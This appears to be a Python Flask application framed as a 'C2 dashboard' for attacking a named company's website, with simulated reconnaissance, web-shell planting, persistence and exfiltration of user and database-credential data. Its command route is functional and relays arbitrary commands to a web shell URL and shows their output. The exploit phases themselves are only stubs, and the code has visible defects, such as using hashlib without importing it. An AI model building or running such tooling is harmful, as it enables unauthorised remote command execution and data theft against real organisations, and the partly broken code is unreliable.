#!/usr/bin/env python3
"""
Tysons Limited - Web-Based Management Dashboard
Flask application for remote management
"""

from flask import Flask, render_template, request, jsonify, session, redirect, url_for
import json
import time
import threading
import subprocess
import requests
import base64
from datetime import datetime

app = Flask(__name__)
app.secret_key = hashlib.sha256(b"TysonsDashboard2024").hexdigest()

# Global state
exploit_state = {
    'running': False,
    'status': 'idle',
    'target': '',
    'shells': [],
    'data': {},
    'logs': [],
    'last_update': None
}

# ============================================================================
# ROUTES
# ============================================================================

@app.route('/')
def index():
    """Dashboard home page"""
    return render_template('dashboard.html', state=exploit_state)

@app.route('/api/status')
def api_status():
    """API endpoint for status"""
    return jsonify(exploit_state)

@app.route('/api/start', methods=['POST'])
def api_start():
    """Start exploitation"""
    data = request.get_json()
    target = data.get('target', 'https://www.tysons.co.ke/properties')
    attacker_ip = data.get('attacker_ip', '0.0.0.0')
    attacker_port = data.get('attacker_port', 4444)
    
    if not exploit_state['running']:
        # Start exploitation in background
        thread = threading.Thread(target=run_exploit, args=(target, attacker_ip, attacker_port))
        thread.daemon = True
        thread.start()
        exploit_state['running'] = True
        exploit_state['status'] = 'running'
        exploit_state['target'] = target
    
    return jsonify({'status': 'started'})

@app.route('/api/stop', methods=['POST'])
def api_stop():
    """Stop exploitation"""
    exploit_state['running'] = False
    exploit_state['status'] = 'stopped'
    return jsonify({'status': 'stopped'})

@app.route('/api/shells')
def api_shells():
    """Get shells"""
    return jsonify({'shells': exploit_state['shells']})

@app.route('/api/data')
def api_data():
    """Get exfiltrated data"""
    return jsonify(exploit_state['data'])

@app.route('/api/execute', methods=['POST'])
def api_execute():
    """Execute command on shell"""
    data = request.get_json()
    command = data.get('command')
    shell_url = data.get('shell_url')
    
    if not shell_url or not command:
        return jsonify({'error': 'Missing parameters'})
    
    try:
        response = requests.get(
            f"{shell_url}?cmd={command}",
            timeout=10
        )
        return jsonify({
            'output': response.text if response.status_code == 200 else 'Error',
            'status': 'success'
        })
    except Exception as e:
        return jsonify({'error': str(e), 'status': 'error'})

# ============================================================================
# BACKGROUND EXPLOITATION
# ============================================================================

def run_exploit(target, attacker_ip, attacker_port):
    """Run exploitation in background"""
    global exploit_state
    
    try:
        exploit_state['status'] = 'reconnaissance'
        exploit_state['logs'].append(f"[{datetime.now()}] Starting reconnaissance on {target}")
        
        # Simulate exploitation phases
        phases = ['reconnaissance', 'exploitation', 'persistence', 'exfiltration']
        
        for phase in phases:
            if not exploit_state['running']:
                break
            
            exploit_state['status'] = phase
            exploit_state['logs'].append(f"[{datetime.now()}] Phase: {phase}")
            
            # Simulate phase execution
            time.sleep(2)
            
            if phase == 'exploitation':
                exploit_state['shells'].append({
                    'url': f"{target}/wp-content/uploads/.shell_{int(time.time())}.php",
                    'type': 'web_shell',
                    'status': 'active'
                })
            
            if phase == 'exfiltration':
                exploit_state['data']['users'] = [{'id': 1, 'name': 'esanya'}]
                exploit_state['data']['posts'] = [{'id': 454, 'title': 'Sample Post'}]
                exploit_state['data']['credentials'] = {
                    'DB_NAME': 'wp_database',
                    'DB_USER': 'wp_user'
                }
        
        exploit_state['status'] = 'completed'
        exploit_state['running'] = False
        exploit_state['logs'].append(f"[{datetime.now()}] Exploitation completed!")
        
    except Exception as e:
        exploit_state['status'] = 'error'
        exploit_state['running'] = False
        exploit_state['logs'].append(f"[{datetime.now()}] Error: {e}")

# ============================================================================
# HTML TEMPLATES
# ============================================================================

TEMPLATE_DASHBOARD = """
<!DOCTYPE html>
<html>
<head>
    <title>Tysons Limited - Exploitation Dashboard</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body { font-family: 'Courier New', monospace; background: #0a0e17; color: #00ff41; padding: 20px; }
        .container { max-width: 1400px; margin: 0 auto; }
        .header { display: flex; justify-content: space-between; align-items: center; border-bottom: 1px solid #00ff41; padding-bottom: 20px; margin-bottom: 20px; }
        .title { font-size: 28px; font-weight: bold; text-shadow: 0 0 10px #00ff41; }
        .status { padding: 8px 16px; border: 1px solid #00ff41; border-radius: 4px; font-size: 14px; }
        .grid { display: grid; grid-template-columns: repeat(3, 1fr); gap: 20px; margin-bottom: 20px; }
        .card { border: 1px solid #00ff41; padding: 20px; border-radius: 8px; background: rgba(0, 255, 65, 0.05); }
        .card-title { font-size: 14px; color: #00ff41; opacity: 0.7; margin-bottom: 10px; }
        .card-value { font-size: 24px; font-weight: bold; }
        .logs { border: 1px solid #00ff41; padding: 20px; border-radius: 8px; height: 200px; overflow-y: auto; font-size: 12px; }
        .log-entry { padding: 2px 0; border-bottom: 1px solid rgba(0, 255, 65, 0.1); }
        .log-time { color: #00ff41; opacity: 0.5; margin-right: 10px; }
        .button { background: transparent; border: 1px solid #00ff41; color: #00ff41; padding: 10px 20px; cursor: pointer; font-family: 'Courier New', monospace; border-radius: 4px; transition: all 0.3s; }
        .button:hover { background: #00ff41; color: #0a0e17; }
        .button-stop { border-color: #ff0044; color: #ff0044; }
        .button-stop:hover { background: #ff0044; color: #0a0e17; }
        .shell-list { margin-top: 10px; }
        .shell-item { padding: 5px 10px; margin: 5px 0; border-left: 3px solid #00ff41; background: rgba(0, 255, 65, 0.05); }
        .commands { margin-top: 20px; }
        .command-input { width: 100%; padding: 10px; background: #0a0e17; border: 1px solid #00ff41; color: #00ff41; font-family: 'Courier New', monospace; }
        .command-output { margin-top: 10px; padding: 10px; background: rgba(0, 255, 65, 0.05); border: 1px solid #00ff41; border-radius: 4px; max-height: 200px; overflow-y: auto; }
    </style>
</head>
<body>
    <div class="container">
        <div class="header">
            <div class="title">🎯 TYSONS C2 DASHBOARD</div>
            <div>
                <span id="status" class="status">IDLE</span>
                <button class="button" onclick="startExploit()">START</button>
                <button class="button button-stop" onclick="stopExploit()">STOP</button>
            </div>
        </div>
        
        <div class="grid">
            <div class="card">
                <div class="card-title">TARGET</div>
                <div class="card-value" id="target">Not set</div>
            </div>
            <div class="card">
                <div class="card-title">SHELLS</div>
                <div class="card-value" id="shells">0</div>
            </div>
            <div class="card">
                <div class="card-title">DATA EXTRACTED</div>
                <div class="card-value" id="data">0</div>
            </div>
        </div>
        
        <div class="grid" style="grid-template-columns: 2fr 1fr;">
            <div>
                <div class="card" style="min-height: 300px;">
                    <div class="card-title">SHELLS</div>
                    <div id="shell-list" class="shell-list">
                        <div style="color: #00ff41; opacity: 0.5;">No shells available</div>
                    </div>
                    <div class="commands">
                        <input type="text" id="command" class="command-input" placeholder="Enter command..." onkeypress="if(event.key==='Enter') executeCommand()">
                        <div id="command-output" class="command-output"></div>
                    </div>
                </div>
            </div>
            <div>
                <div class="card" style="min-height: 300px;">
                    <div class="card-title">EXFILTRATED DATA</div>
                    <div id="data-list">
                        <div style="color: #00ff41; opacity: 0.5;">No data extracted</div>
                    </div>
                </div>
            </div>
        </div>
        
        <div class="card" style="margin-top: 20px;">
            <div class="card-title">CONSOLE</div>
            <div id="logs" class="logs">
                <div class="log-entry"><span class="log-time">[SYSTEM]</span> Dashboard initialized</div>
            </div>
        </div>
    </div>
    
    <script>
        let currentShell = null;
        
        function updateStatus() {
            fetch('/api/status')
                .then(r => r.json())
                .then(data => {
                    document.getElementById('status').textContent = data.status.toUpperCase();
                    document.getElementById('status').style.color = data.running ? '#00ff41' : '#ff0044';
                    document.getElementById('target').textContent = data.target || 'Not set';
                    document.getElementById('shells').textContent = data.shells ? data.shells.length : 0;
                    
                    // Update shell list
                    if (data.shells && data.shells.length > 0) {
                        let html = '';
                        data.shells.forEach((shell, i) => {
                            html += `<div class="shell-item" onclick="selectShell('${shell.url}')">
                                Shell #${i+1}: ${shell.url}
                                <span style="color: #00ff41; opacity: 0.5;">[${shell.status}]</span>
                            </div>`;
                        });
                        document.getElementById('shell-list').innerHTML = html;
                    }
                    
                    // Update data
                    if (data.data && Object.keys(data.data).length > 0) {
                        let html = '';
                        for (let key in data.data) {
                            html += `<div class="shell-item">${key}: ${Array.isArray(data.data[key]) ? data.data[key].length + ' records' : 'object'}</div>`;
                        }
                        document.getElementById('data-list').innerHTML = html;
                    }
                    
                    // Update logs
                    if (data.logs && data.logs.length > 0) {
                        let html = '';
                        data.logs.forEach(log => {
                            html += `<div class="log-entry"><span class="log-time">[${log.substring(1, 20)}]</span> ${log}</div>`;
                        });
                        document.getElementById('logs').innerHTML = html;
                        document.getElementById('logs').scrollTop = document.getElementById('logs').scrollHeight;
                    }
                });
        }
        
        function startExploit() {
            const target = prompt('Enter target URL:', 'https://www.tysons.co.ke/properties');
            if (!target) return;
            
            const ip = prompt('Enter attacker IP:', '0.0.0.0');
            if (!ip) return;
            
            const port = prompt('Enter attacker port:', '4444');
            if (!port) return;
            
            fetch('/api/start', {
                method: 'POST',
                headers: {'Content-Type': 'application/json'},
                body: JSON.stringify({target, attacker_ip: ip, attacker_port: parseInt(port)})
            }).then(r => r.json()).then(data => {
                console.log('Started:', data);
                updateStatus();
            });
        }
        
        function stopExploit() {
            fetch('/api/stop', {method: 'POST'})
                .then(r => r.json())
                .then(data => {
                    console.log('Stopped:', data);
                    updateStatus();
                });
        }
        
        function selectShell(url) {
            currentShell = url;
            document.getElementById('command').placeholder = `Enter command on ${url}`;
        }
        
        function executeCommand() {
            const cmd = document.getElementById('command').value;
            if (!cmd || !currentShell) return;
            
            fetch('/api/execute', {
                method: 'POST',
                headers: {'Content-Type': 'application/json'},
                body: JSON.stringify({command: cmd, shell_url: currentShell})
            }).then(r => r.json()).then(data => {
                document.getElementById('command-output').innerHTML = data.output || data.error || 'No output';
                document.getElementById('command').value = '';
            });
        }
        
        // Update every 2 seconds
        setInterval(updateStatus, 2000);
        updateStatus();
    </script>
</body>
</html>
"""

# ============================================================================
# MAIN
# ============================================================================

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5000, debug=True, threaded=True)
